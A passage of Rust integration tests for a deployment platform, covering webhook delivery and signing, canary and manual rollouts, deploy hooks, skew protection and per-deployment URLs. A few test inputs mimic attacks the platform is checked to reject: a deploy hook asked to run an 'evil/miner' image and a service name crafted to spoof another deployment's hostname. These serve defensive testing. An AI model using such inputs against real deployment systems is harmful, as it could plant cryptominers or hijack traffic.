    assert!(!list.to_string().contains(&secret) && !list.to_string().contains("/hook"), "neither the secret nor the URL comes back: {list}");
    assert_eq!(call(&w.api, "POST", &format!("{base}/{}/test", hook["id"].as_str().unwrap()), None).await.1["ok"], true);
    // A Teams workflow gets an Adaptive Card, a Google Chat space text.
    let chats: Arc<parking_lot::Mutex<Vec<(String, Value)>>> = Default::default();
    let c = chats.clone();
    let chat_at = serve(axum::Router::new().fallback(move |uri: axum::http::Uri, b: bytes::Bytes| {
        let c = c.clone();
        async move {
            c.lock().push((uri.path().to_string(), serde_json::from_slice(&b).unwrap_or(Value::Null)));
            StatusCode::OK
        }
    }))
    .await;
    for (kind, path) in [("teams", "/workflows/abc"), ("googlechat", "/v1/spaces/AAA/messages")] {
        let (st, t) = call(&w.api, "POST", &base, Some(json!({"kind": kind, "url": format!("http://{chat_at}{path}")}))).await;
        assert_eq!(st, StatusCode::CREATED, "{t}");
        assert!(call(&w.api, "POST", &format!("{base}/{}/test", t["id"].as_str().unwrap()), None).await.0.is_success());
    }
    for _ in 0..1000 {
        if chats.lock().len() >= 2 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let seen = chats.lock().clone();
    let teams = &seen.iter().find(|(p, _)| p == "/workflows/abc").expect("teams").1;
    assert_eq!(teams["attachments"][0]["contentType"], "application/vnd.microsoft.card.adaptive", "{teams}");
    let chat = &seen.iter().find(|(p, _)| p.starts_with("/v1/spaces/")).expect("google chat").1;
    assert!(chat["text"].is_string(), "{chat}");
    // Edited in place: what's given changes, the rest (and its URL and secret) stays.
    let (st, edited) = call(&w.api, "PATCH", &format!("{base}/{}", down["id"].as_str().unwrap()), Some(json!({"events": ["deploy.failed", "crash_loop"], "environments": ["production"]}))).await;
    assert_eq!(st, StatusCode::OK, "{edited}");
    assert_eq!((&edited["events"], &edited["environments"], &edited["host"]), (&json!(["deploy.failed", "crash_loop"]), &json!(["production"]), &down["host"]), "{edited}");
    let (st, v) = call(&w.api, "PATCH", &format!("{base}/{}", down["id"].as_str().unwrap()), Some(json!({"url": "https://example.com/x"}))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "a new URL is a new target: {v}");
    call(&w.api, "PATCH", &format!("{base}/{}", down["id"].as_str().unwrap()), Some(json!({"environments": null}))).await;
    // A deploy fails its health check: both targets get a try.
    let (svc, _) = image_service(&w, "api", json!({"port": 80, "health_path": "/healthz", "health_timeout_s": 1})).await;
    let id = svc["id"].as_str().unwrap();
    call(&w.api, "PATCH", &format!("/v1/apps/services/{id}/environments/production/variables"), Some(json!({"set": {"FAKE_UNHEALTHY": "1"}}))).await;
    let (_, d) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/deploys"), Some(json!({}))).await;
    assert_eq!(settled(&w, id, "production", d["id"].as_str().unwrap()).await["status"], "failed");
    let mut sent = None;
    for _ in 0..1000 {
        if let Some(x) = got.lock().iter().find(|(_, b)| b["type"] == "deploy.failed").cloned() {
            sent = Some(x);
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let (h, body) = sent.expect("the webhook got deploy.failed");
    assert_eq!((body["service"].as_str(), body["environment"].as_str()), (Some(id), Some("production")));
    assert!(body["text"].as_str().unwrap().contains("health check"), "{body}");
    // Signed: HMAC-SHA256 of "<timestamp>.<body>" with the target's secret.
    let raw = serde_json::to_vec(&body).unwrap();
    let mut mac = hmac::Hmac::<sha2::Sha256>::new_from_slice(secret.as_bytes()).unwrap();
    mac.update(h["x-roll-timestamp"].as_bytes());
    mac.update(b".");
    mac.update(&raw);
    let want: String = mac.finalize().into_bytes().iter().map(|b| format!("{b:02x}")).collect();
    assert_eq!(h["x-roll-signature-256"].to_str().unwrap(), format!("sha256={want}"));
    // Seconds at send time (a retry passes a receiver's replay window), and the delivery's id.
    assert!((h["x-roll-timestamp"].to_str().unwrap().parse::<i64>().unwrap() - code_sql::now_ms() / 1000).abs() < 120);
    assert!(h.contains_key("x-roll-delivery"));
    // The failing one is logged and waits to try again.
    // Tried at once, as the other was (the eight at a time run side by side: a moment apart).
    let log = get_until(&w.api, &format!("{base}/{}/deliveries", down["id"].as_str().unwrap()), |l| l[0]["attempts"].as_u64().is_some_and(|n| n >= 1)).await;
    let first = &log.as_array().unwrap()[0];
    assert_eq!((first["status"].as_str(), first["attempts"].as_u64(), first["code"].as_u64()), (Some("pending"), Some(1), Some(500)), "{log}");
    // Targets are checked: not a URL that isn't one, not Slack anywhere but Slack.
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"url": "ftp://x"}))).await.0, StatusCode::BAD_REQUEST);
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"url": "https://hooks.example.com/x", "events": ["nope"]}))).await.0, StatusCode::BAD_REQUEST);
    // A target follows the environments and services it names, and leaves previews out unless
    // asked: each pull request's failed deploys don't reach the team's channel.
    assert_eq!(hook["previews"], false, "{hook}");
    let (_, staging) = call(&w.api, "POST", &base, Some(json!({"url": format!("http://{ok_at}/staging"), "events": ["deploy.failed"], "environments": ["staging"]}))).await;
    let (_, by_name) = call(&w.api, "POST", &base, Some(json!({"url": format!("http://{ok_at}/api"), "events": ["deploy.failed"], "services": ["api"], "previews": true}))).await;
    assert_eq!(by_name["services"], json!([id]), "kept by id: {by_name}");
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"url": format!("http://{ok_at}/x"), "services": ["nope"]}))).await.0, StatusCode::BAD_REQUEST);
    assert_eq!(call(&w.api, "PUT", &format!("/v1/apps/services/{id}/environments/pr-1"), Some(json!({"ephemeral": true}))).await.0, StatusCode::OK);
    let sid = id.to_string();
    w.apps.db(move |s| s.add_event("deploy.failed", &sid, "pr-1", None, &json!({"error": "a preview's"}))).await.unwrap();
    let sid = id.to_string();
    w.apps.db(move |s| s.add_event("deploy.failed", &sid, "production", None, &json!({"error": "production's"}))).await.unwrap();
    let seqs = |env: &'static str| {
        let api = w.api.clone();
        async move {
            let ev = call(&api, "GET", "/v1/apps/events?after=0&limit=1000", None).await.1;
            ev["events"].as_array().unwrap().iter().filter(|e| e["environment"] == env && e["data"]["error"].is_string()).map(|e| e["seq"].as_i64().unwrap()).collect::<Vec<_>>()
        }
    };
    let (pr, prod) = (seqs("pr-1").await, seqs("production").await);
    let (pr, prod) = (vec![*pr.last().unwrap()], vec![*prod.last().unwrap()]);
    let got_of = |t: &Value| format!("{base}/{}/deliveries", t["id"].as_str().unwrap());
    let has = |log: &Value, seq: i64| log.as_array().unwrap().iter().any(|d| d["event"] == seq);
    let log = get_until(&w.api, &got_of(&by_name), |l| has(l, pr[0]) && has(l, prod[0])).await;
    assert!(has(&log, pr[0]) && has(&log, prod[0]), "the service's, previews too: {log}");
    let log = get_until(&w.api, &got_of(&hook), |l| l.as_array().unwrap().iter().any(|d| d["event"] == prod[0] && d["status"] == "delivered")).await;
    assert!(!has(&log, pr[0]), "not a preview's: {log}");
    // Redelivered (GitHub's, Stripe's): from its first try, its delivery id kept; not while
    // it's still being tried, nor another target's.
    let did = log.as_array().unwrap().iter().find(|d| d["event"] == prod[0]).unwrap()["id"].as_str().unwrap().to_string();
    let again = |t: &Value, d: &str| format!("{base}/{}/deliveries/{d}/redeliver", t["id"].as_str().unwrap());
    let (st, d) = call(&w.api, "POST", &again(&hook, &did), None).await;
    assert_eq!((st, d["status"].as_str(), d["attempts"].as_u64()), (StatusCode::OK, Some("pending"), Some(0)), "{d}");
    // The failing target's is still being tried (between its retries): not sent again.
    let down_log = call(&w.api, "GET", &got_of(&down), None).await.1;
    let pending = down_log.as_array().unwrap().iter().find(|d| d["status"] == "pending").unwrap()["id"].as_str().unwrap().to_string();
    assert_eq!(call(&w.api, "POST", &again(&down, &pending), None).await.0, StatusCode::CONFLICT, "still being tried: {down_log}");
    assert_eq!(call(&w.api, "POST", &again(&staging, &did), None).await.0, StatusCode::NOT_FOUND, "another target's");
    let mut twice = 0;
    for _ in 0..1000 {
        twice = got.lock().iter().filter(|(h, b)| h["x-roll-delivery"] == did.as_str() && b["text"].as_str().is_some_and(|t| t.contains("production's"))).count();
        if twice >= 2 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(twice, 2, "sent again with the same id");
    let log = call(&w.api, "GET", &got_of(&staging), None).await.1;
    assert!(!has(&log, pr[0]) && !has(&log, prod[0]), "staging's only: {log}");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_gradual_rollout_shares_requests_and_rolls_back_a_deployment_that_errors() {
    let w = world().await;
    let run = json!({"port": 80, "min_instances": 1, "rollout": {"steps": [50], "step_s": 1, "error_pct": 20}});
    // The first deployment has nothing to share requests with: it switches at once.
    let (svc, d1) = image_service(&w, "api", run).await;
    assert_eq!(d1["status"], "active", "{d1}");
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    let (_, env) = call(&w.api, "GET", &base, None).await;
    let h = host(&env["url"]);
    // Traffic all along, as a live site has: what answered, by deployment.
    let traffic = |w: &World, stop: Arc<std::sync::atomic::AtomicBool>| {
        let (public, h) = (w.public.clone(), h.clone());
        tokio::spawn(async move {
            let mut seen: Vec<(u16, String)> = Vec::new();
            while !stop.load(std::sync::atomic::Ordering::SeqCst) {
                let req = Request::builder().uri("/").header("host", &h).body(Body::empty()).unwrap();
                let resp = public.clone().oneshot(req).await.unwrap();
                let st = resp.status().as_u16();
                let b = resp.into_body().collect().await.unwrap().to_bytes();
                let v: Value = serde_json::from_slice(&b).unwrap_or(Value::Null);
                seen.push((st, v["deployment"].as_str().unwrap_or("").to_string()));
                tokio::time::sleep(Duration::from_millis(2)).await;
            }
            seen
        })
    };

    // A good deployment takes half the requests for its step, then all of them.
    let stop = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let t = traffic(&w, stop.clone());
    let (_, d2) = call(&w.api, "POST", &format!("{base}/deploys"), Some(json!({}))).await;
    // A visitor keeps their deployment through the step: bucket 10 is under the 50% share, 90
    // isn't; a visitor without a bucket is given one.
    let canary = get_until(&w.api, &base, |e| e["canary"].is_object()).await;
    let new_id = canary["canary"]["deployment"].clone();
    let as_visitor = |cookie: Option<&'static str>| {
        let (public, h) = (w.public.clone(), h.clone());
        async move {
            let mut req = Request::builder().uri("/").header("host", &h);
            if let Some(c) = cookie {
                req = req.header("cookie", c);
            }
            let resp = public.oneshot(req.body(Body::empty()).unwrap()).await.unwrap();
            let set = resp.headers().get("set-cookie").map(|v| v.to_str().unwrap().to_string());
            let b = resp.into_body().collect().await.unwrap().to_bytes();
            (serde_json::from_slice::<Value>(&b).unwrap()["deployment"].clone(), set)
        }
    };
    for _ in 0..5 {
        assert_eq!(as_visitor(Some("theme=dark; roll_bucket=10")).await, (new_id.clone(), None));
        assert_eq!(as_visitor(Some("roll_bucket=90")).await, (d1["id"].clone(), None));
    }
    assert!(as_visitor(None).await.1.is_some_and(|c| c.starts_with("roll_bucket=")), "a new visitor gets a bucket");
    let d2 = settled(&w, &id, "production", d2["id"].as_str().unwrap()).await;
    assert_eq!(d2["status"], "active", "{d2}");
    assert_eq!(new_id, d2["id"]);
    assert!(d2["steps"].as_array().unwrap().iter().any(|s| s["step"] == "canary_50"), "{d2}");
    stop.store(true, std::sync::atomic::Ordering::SeqCst);
    let seen = t.await.unwrap();
    assert!(seen.iter().all(|(st, _)| *st == 200), "no request failed during the rollout");
    let old = seen.iter().filter(|(_, d)| *d == d1["id"]).count();
    let new = seen.iter().filter(|(_, d)| *d == d2["id"]).count();
    assert!(old > 20 && new > 20, "both answered during the step: {old} old, {new} new");
    for _ in 0..5 {
        let (st, v) = visit(&w, &h, "/").await;
        assert_eq!((st, v["deployment"].clone()), (StatusCode::OK, d2["id"].clone()));
    }

    // One that answers 5xx is rolled back mid-step; the old one never stopped serving.
    call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"set": {"FAKE_UNHEALTHY": "1"}}))).await;
    let stop = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let t = traffic(&w, stop.clone());
    let (_, d3) = call(&w.api, "POST", &format!("{base}/deploys"), Some(json!({}))).await;
    let d3 = settled(&w, &id, "production", d3["id"].as_str().unwrap()).await;
    stop.store(true, std::sync::atomic::Ordering::SeqCst);
    t.await.unwrap();
    assert_eq!(d3["status"], "failed", "{d3}");
    assert!(d3["error"].as_str().unwrap().contains("rolled back at 50%"), "{d3}");
    let (_, env) = call(&w.api, "GET", &base, None).await;
    assert_eq!(env["active"]["id"], d2["id"]);
    let (st, v) = visit(&w, &h, "/").await;
    assert_eq!((st, v["deployment"].clone()), (StatusCode::OK, d2["id"].clone()));
    for _ in 0..300 {
        if w.fake.instances(&id).iter().all(|(_, dep, _)| *dep == d2["id"]) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert!(w.fake.instances(&id).iter().all(|(_, dep, _)| *dep == d2["id"]), "the canary's instances are gone");
    // A manual rollout (Vercel's manual rolling releases): its step passes, then it waits for a
    // person; advanced past its last step it's live, rolled back by one it fails.
    // Its step needs requests to pass, as every step does.
    call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"unset": ["FAKE_UNHEALTHY"]}))).await;
    let stop = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let t = traffic(&w, stop.clone());
    let (st, s) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"rollout": {"steps": [50], "step_s": 1, "error_pct": 20, "manual": true}}}))).await;
    assert_eq!(st, StatusCode::OK, "{s}");
    let (_, d4) = call(&w.api, "POST", &format!("{base}/deploys"), Some(json!({}))).await;
    let d4 = d4["id"].as_str().unwrap().to_string();
    let held = get_until(&w.api, &base, |e| e["canary"]["waiting"] == true).await;
    assert_eq!((held["canary"]["deployment"].as_str(), held["active"]["id"].as_str()), (Some(d4.as_str()), d2["id"].as_str()), "held at 50%, the old one still live: {held}");
    let events = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
    assert!(events["events"].as_array().unwrap().iter().any(|e| e["kind"] == "rollout.waiting" && e["deployment"] == d4.as_str() && e["data"]["share"] == 50), "someone is told: {events}");
    let act = |dep: String, action: &'static str| {
        let (api, base) = (w.api.clone(), base.clone());
        async move { call(&api, "POST", &format!("{base}/deploys/{dep}/rollout"), Some(json!({ "action": action }))).await.0 }
    };
    // An answer to another step than the one it's held at (a card in chat left from before)
    // moves nothing.
    assert_eq!(call(&w.api, "POST", &format!("{base}/deploys/{d4}/rollout"), Some(json!({ "action": "abort", "share": 10 }))).await.0, StatusCode::CONFLICT, "held at 50, not 10");
    assert_eq!(act(d4.clone(), "advance").await, StatusCode::ACCEPTED);
    assert_eq!(settled(&w, &id, "production", &d4).await["status"], "active");
    assert_eq!(act(d4.clone(), "advance").await, StatusCode::CONFLICT, "not waiting any more");
    let (_, d5) = call(&w.api, "POST", &format!("{base}/deploys"), Some(json!({}))).await;
    let d5 = d5["id"].as_str().unwrap().to_string();
    get_until(&w.api, &base, |e| e["canary"]["waiting"] == true).await;
    assert_eq!(act(d5.clone(), "abort").await, StatusCode::ACCEPTED);
    let d5 = settled(&w, &id, "production", &d5).await;
    assert!(d5["status"] == "failed" && d5["error"].as_str().unwrap().contains("by a person"), "{d5}");
    stop.store(true, std::sync::atomic::Ordering::SeqCst);
    t.await.unwrap();
    assert_eq!(call(&w.api, "GET", &base, None).await.1["active"]["id"].as_str(), Some(d4.as_str()));
    // A rollout that checks first (`rollout.checks`, Checkly's deployment checks): the browser
    // checks run against the new deployment's own URL before it takes a request; one that fails
    // rolls it back with the old deployment still live.
    *w.fake.check_pages.lock() = Some(w.public.clone());
    let (st, s) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"rollout": {"steps": [50], "step_s": 1, "error_pct": 20, "checks": true}}}))).await;
    assert_eq!(st, StatusCode::OK, "{s}");
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"checks": [{"name": "home", "path": "/", "every_s": 3600, "browser": "throw new Error('broken')"}]}))).await.0, StatusCode::OK);
    let (_, d6) = call(&w.api, "POST", &format!("{base}/deploys"), Some(json!({}))).await;
    let d6 = settled(&w, &id, "production", d6["id"].as_str().unwrap()).await;
    assert!(d6["status"] == "failed" && d6["error"].as_str().unwrap_or_default().contains("browser check home failed: new Error('broken')"), "{d6}");
    assert_eq!(call(&w.api, "GET", &base, None).await.1["active"]["id"].as_str(), Some(d4.as_str()), "the old one stays live");
    // `run.drain_s`: a request still in flight to the deployment being replaced gets to finish
    // (the world's own drain is 50 ms).
    let (slow, _) = image_service(&w, "slow", json!({"port": 80, "drain_s": 5})).await;
    let sid = slow["id"].as_str().unwrap().to_string();
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{sid}"), Some(json!({"run": {"drain_s": 0}}))).await.0, StatusCode::BAD_REQUEST);
    let sh = host(&slow["environments"][0]["url"]);
    visit(&w, &sh, "/").await;
    let in_flight = tokio::spawn({
        let (public, sh) = (w.public.clone(), sh.clone());
        async move { public.oneshot(Request::builder().uri("/sleep/300").header("host", sh).body(Body::empty()).unwrap()).await.unwrap().status() }
    });
    tokio::time::sleep(Duration::from_millis(50)).await;
    let (_, r) = call(&w.api, "POST", &format!("/v1/apps/services/{sid}/environments/production/redeploy"), Some(json!({}))).await;
    settled(&w, &sid, "production", r["id"].as_str().unwrap()).await;
    assert_eq!(in_flight.await.unwrap(), StatusCode::OK, "it finished on the old instance");
}

/// The service page follows a service instead of polling it: a tick when someone changes it,
/// and when an instance wakes with nobody changing anything.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_services_changes_are_streamed_as_they_happen() {
    let w = world().await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let req = Request::builder().uri(format!("/v1/apps/services/{id}/changes")).body(Body::empty()).unwrap();
    let resp = w.api.clone().oneshot(req).await.unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let mut body = resp.into_body();
    async fn next(body: &mut Body) -> String {
        loop {
            let f = body.frame().await.unwrap().unwrap();
            if let Some(e) = f.data_ref().and_then(|d| String::from_utf8_lossy(d).lines().find_map(|l| l.strip_prefix("event:").map(|e| e.trim().to_string()))) {
                return e;
            }
        }
    }
    assert_eq!(tokio::time::timeout(Duration::from_secs(3), next(&mut body)).await.unwrap(), "ready");
    let (st, _) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"concurrency": 10}}))).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(tokio::time::timeout(Duration::from_secs(3), next(&mut body)).await.expect("a tick for the change"), "changed");
    let (_, env) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production"), None).await;
    assert_eq!(visit(&w, &host(&env["url"]), "/").await.0, StatusCode::OK);
    assert_eq!(tokio::time::timeout(Duration::from_secs(3), next(&mut body)).await.expect("a tick for the wake"), "changed");
}

/// A deploy hook deploys its environment with nothing but its URL, only the service's own image
/// repository, and stops working when removed.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_deploy_hook_deploys_with_its_url_alone() {
    let w = world().await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    let hooks = w.api.clone();
    let (st, h) = call(&w.api, "POST", &format!("{base}/hook"), None).await;
    assert_eq!(st, StatusCode::CREATED, "{h}");
    let path = h["path"].as_str().unwrap().to_string();
    assert_eq!(call(&w.api, "GET", &base, None).await.1["hook"], true);
    // One character off (never the same one: `x` is in the alphabet too).
    let wrong = format!("{}{}", &path[..path.len() - 1], if path.ends_with('x') { 'y' } else { 'x' });
    assert_eq!(call(&hooks, "POST", &wrong, None).await.0, StatusCode::NOT_FOUND, "a wrong token is a 404 like any other");
    let (st, d) = call(&hooks, "POST", &format!("{path}?image=nginx:1.28"), None).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{d}");
    let d = settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    assert_eq!((d["status"].as_str(), d["actor"].as_str()), (Some("active"), Some("deploy hook")), "{d}");
    assert!(d["image"].as_str().unwrap().starts_with("nginx:1.28"), "{d}");
    assert_eq!(call(&hooks, "POST", &format!("{path}?image=evil/miner:1"), None).await.0, StatusCode::BAD_REQUEST, "only its own repository");
    assert!(path.rsplit('/').next().unwrap().starts_with("rlk_"), "a secret scanners know: {path}");
    let (_, activity) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/activity"), None).await;
    assert!(activity.as_array().unwrap().iter().any(|e| e["kind"] == "audit.hook.deployed" && e["data"]["deployment"] == d["id"]), "{activity}");
    assert_eq!(call(&w.api, "DELETE", &format!("{base}/hook"), None).await.0, StatusCode::NO_CONTENT);
    assert_eq!(call(&hooks, "POST", &path, None).await.0, StatusCode::NOT_FOUND, "removed, it's gone");
}

/// Skew protection (Vercel's, `run.skew_protection`): a request that names an earlier live
/// deployment (its header or `?dpl=`) goes to it; a page load gets what's live and a cookie
/// naming it; a deployment that was never this environment's live one is never reached so.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_request_naming_an_earlier_deployment_goes_to_it() {
    let w = world().await;
    let (svc, d1) = image_service(&w, "web", json!({"port": 80, "skew_protection": true})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    let h = host(&call(&w.api, "GET", &base, None).await.1["url"]);
    // As a Next.js build's would: the id roll gave its build (`NEXT_DEPLOYMENT_ID`), in its plan.
    let d1 = settled(&w, &id, "production", d1["id"].as_str().unwrap()).await;
    w.apps.store.set_built(d1["id"].as_str().unwrap(), d1["image"].as_str().unwrap(), Some(&json!({"next_deployment_id": "nb_0a1b2c3d"})), None).unwrap();
    let (_, d2) = call(&w.api, "POST", &format!("{base}/deploys"), Some(json!({}))).await;
    let d2 = settled(&w, &id, "production", d2["id"].as_str().unwrap()).await;
    assert_eq!(visit_deployment(&w, &h, d2["id"].as_str().unwrap()).await.1["deployment"], d2["id"]);
    let ask = |path: &str, headers: &[(&str, &str)]| {
        let mut b = Request::builder().uri(path).header("host", h.clone());
        for (k, v) in headers {
            b = b.header(*k, *v);
        }
        let (public, req) = (w.public.clone(), b.body(Body::empty()).unwrap());
        async move {
            let resp = public.oneshot(req).await.unwrap();
            let cookie = resp.headers().get_all("set-cookie").iter().map(|v| v.to_str().unwrap().to_string()).collect::<Vec<_>>().join("; ");
            let v: Value = serde_json::from_slice(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap_or(Value::Null);
            (v["deployment"].clone(), cookie)
        }
    };
    let first = d1["id"].as_str().unwrap();
    assert_eq!(ask("/api", &[("x-deployment-id", first)]).await.0, d1["id"], "its header");
    assert_eq!(ask(&format!("/app.js?dpl={first}"), &[]).await.0, d1["id"], "its query");
    let cookie = format!("__roll_dpl={first}");
    assert_eq!(ask("/api", &[("cookie", &cookie)]).await.0, d1["id"], "the cookie");
    let (dep, set) = ask("/", &[("sec-fetch-dest", "document"), ("cookie", &cookie)]).await;
    assert_eq!(dep, d2["id"], "a page load gets what's live");
    assert!(set.contains(&format!("__roll_dpl={}", d2["id"].as_str().unwrap())), "{set}");
    // Another service's deployment, or one never live here: what's live.
    let (_, theirs) = image_service(&w, "other", json!({"port": 80})).await;
    assert_eq!(ask("/api", &[("x-deployment-id", theirs["id"].as_str().unwrap())]).await.0, d2["id"]);
    assert_eq!(ask("/_next/static/a.js?dpl=nb_0a1b2c3d", &[]).await.0, d1["id"], "its build's Next.js id");
    // Rolled back to that build: a new deployment, the same pages, so what's live answers them.
    let (st, d3) = call(&w.api, "POST", &format!("{base}/deploys/{first}/rollback"), Some(json!({}))).await;
    assert!(st.is_success(), "{d3}");
    let d3 = settled(&w, &id, "production", d3["id"].as_str().unwrap()).await;
    // Once its proxy answers from it (a moment after the store says it's live).
    for _ in 0..250 {
        if ask("/", &[("sec-fetch-dest", "document")]).await.0 == d3["id"] {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!(ask("/api", &[("x-deployment-id", "nb_0a1b2c3d")]).await.0, d3["id"], "{d3}");
}

/// A deployment has its own URL: one deployed without traffic is reached there, not on the
/// environment's, until a rollback to it puts it live.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_deployment_without_traffic_answers_on_its_own_url_until_put_live() {
    let w = world().await;
    let (svc, d1) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    let (_, env) = call(&w.api, "GET", &base, None).await;
    let h = host(&env["url"]);
    let own = |dep: &Value| format!("{}--{h}", dep.as_str().unwrap().trim_start_matches("dep_"));
    assert!(call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"set": {"DATABASE_URL": "postgres://live", "FAKE_ECHO": "DATABASE_URL"}}))).await.0.is_success());
    let (st, d2) = call(&w.api, "POST", &format!("{base}/deploys"), Some(json!({"no_traffic": true}))).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{d2}");
    let d2 = settled(&w, &id, "production", d2["id"].as_str().unwrap()).await;
    assert_eq!(d2["status"], "ready", "{d2}");
    let events = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
    assert!(events["events"].as_array().unwrap().iter().any(|e| e["kind"] == "deploy.ready" && e["deployment"] == d2["id"]), "someone is told it waits: {events}");
    assert_eq!(call(&w.api, "GET", &base, None).await.1["active"]["id"], d1["id"], "nothing switched");
    assert_eq!(visit(&w, &h, "/").await.1["deployment"], d1["id"]);
    let (st, v) = visit(&w, &own(&d2["id"]), "/").await;
    assert_eq!((st, v["deployment"].clone()), (StatusCode::OK, d2["id"].clone()), "its own URL runs it");
    assert_eq!(visit(&w, &own(&d1["id"]), "/").await.1["deployment"], d1["id"], "the live one has its own URL too");
    // Each deployment says its own URL (roll previews' per-commit links): the host just visited.
    assert_eq!(host(&d2["url"]), own(&d2["id"]), "{d2}");
    let listed = call(&w.api, "GET", &format!("{base}/deploys"), None).await.1;
    assert!(listed.as_array().unwrap().iter().all(|d| host(&d["url"]) == own(&d["id"])), "{listed}");
    assert_eq!(visit(&w, &format!("aaaaaaaaaaaa--{h}"), "/").await.0, StatusCode::NOT_FOUND);
    // No environment's hostname can look like a deployment's: slugs never hold `--`.
    let (other, _) = image_service(&w, "abcdefghijkl--victim", json!({"port": 80})).await;
    let (_, oenv) = call(&w.api, "GET", &format!("/v1/apps/services/{}/environments/production", other["id"].as_str().unwrap()), None).await;
    assert!(!oenv["url"].as_str().unwrap_or_else(|| panic!("{oenv}")).contains("--"), "{oenv}");
    // Put live: its image again, no build.
    let (_, d3) = call(&w.api, "POST", &format!("{base}/deploys/{}/rollback", d2["id"].as_str().unwrap()), None).await;
    let d3 = settled(&w, &id, "production", d3["id"].as_str().unwrap()).await;
    assert_eq!((d3["status"].as_str(), &d3["image"]), (Some("active"), &d2["image"]), "{d3}");
    // Live a moment after it reads as live (the switch, then the instances).
    let mut served = Value::Null;
    for _ in 0..100 {
        served = visit(&w, &h, "/").await.1["deployment"].clone();
        if served == d3["id"] {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!(served, d3["id"]);
    // A view of it with values of its own (roll previews' earlier pushes on their own copy of the
    // data): its image at its own URL with some variables given other values, never live, never
    // listed, no one told to put it live.
    let rollback = format!("{base}/deploys/{}/rollback", d3["id"].as_str().unwrap());
    assert_eq!(call(&w.api, "POST", &rollback, Some(json!({"variables": {"DATABASE_URL": "postgres://copy"}}))).await.0, StatusCode::BAD_REQUEST, "never live");
    assert_eq!(call(&w.api, "POST", &rollback, Some(json!({"no_traffic": true, "variables": {"NEW_ONE": "x"}}))).await.0, StatusCode::BAD_REQUEST, "only the environment's own names");
    let (st, v) = call(&w.api, "POST", &rollback, Some(json!({"no_traffic": true, "variables": {"DATABASE_URL": "postgres://copy"}}))).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{v}");
    let view = settled(&w, &id, "production", v["id"].as_str().unwrap()).await;
    assert_eq!(view["status"], "ready", "{view}");
    let events = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
    assert!(!events["events"].as_array().unwrap().iter().any(|e| e["kind"] == "deploy.ready" && e["deployment"] == view["id"]), "no one is told to put a view live");
    let (st, at_view) = visit(&w, &host(&view["url"]), "/").await;
    assert_eq!((st, &at_view["vars"]["DATABASE_URL"]), (StatusCode::OK, &json!("postgres://copy")), "{at_view}");
    assert_eq!(visit(&w, &h, "/").await.1["vars"]["DATABASE_URL"], "postgres://live");
    assert!(!call(&w.api, "GET", &format!("{base}/variables"), None).await.1.to_string().contains("postgres://copy"), "never listed");
}

/// An h2c app (a gRPC server) is spoken HTTP/2 to, with `te: trailers`, and its trailers reach
/// the client; an HTTP/1 app still gets HTTP/1.1. With `health_grpc` its health is gRPC's: a
/// server whose grpc.health.v1 check answers SERVING goes live, one answering NOT_SERVING doesn't.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_h2c_app_gets_http2_and_its_trailers_pass() {
    let w = world().await;
    let (svc, d) = image_service(&w, "grpc", json!({"port": 80, "h2c": true, "health_grpc": ""})).await;
    assert_eq!(d["status"], "active", "{d}");
    let sick = json!({ "project": w.project, "name": "sick", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80, "h2c": true, "health_grpc": "acme.Orders", "health_timeout_s": 1}, "variables": {"FAKE_UNHEALTHY": "1"} });
    let (st, s) = call(&w.api, "POST", "/v1/apps/services", Some(sick)).await;
    assert_eq!(st, StatusCode::CREATED, "{s}");
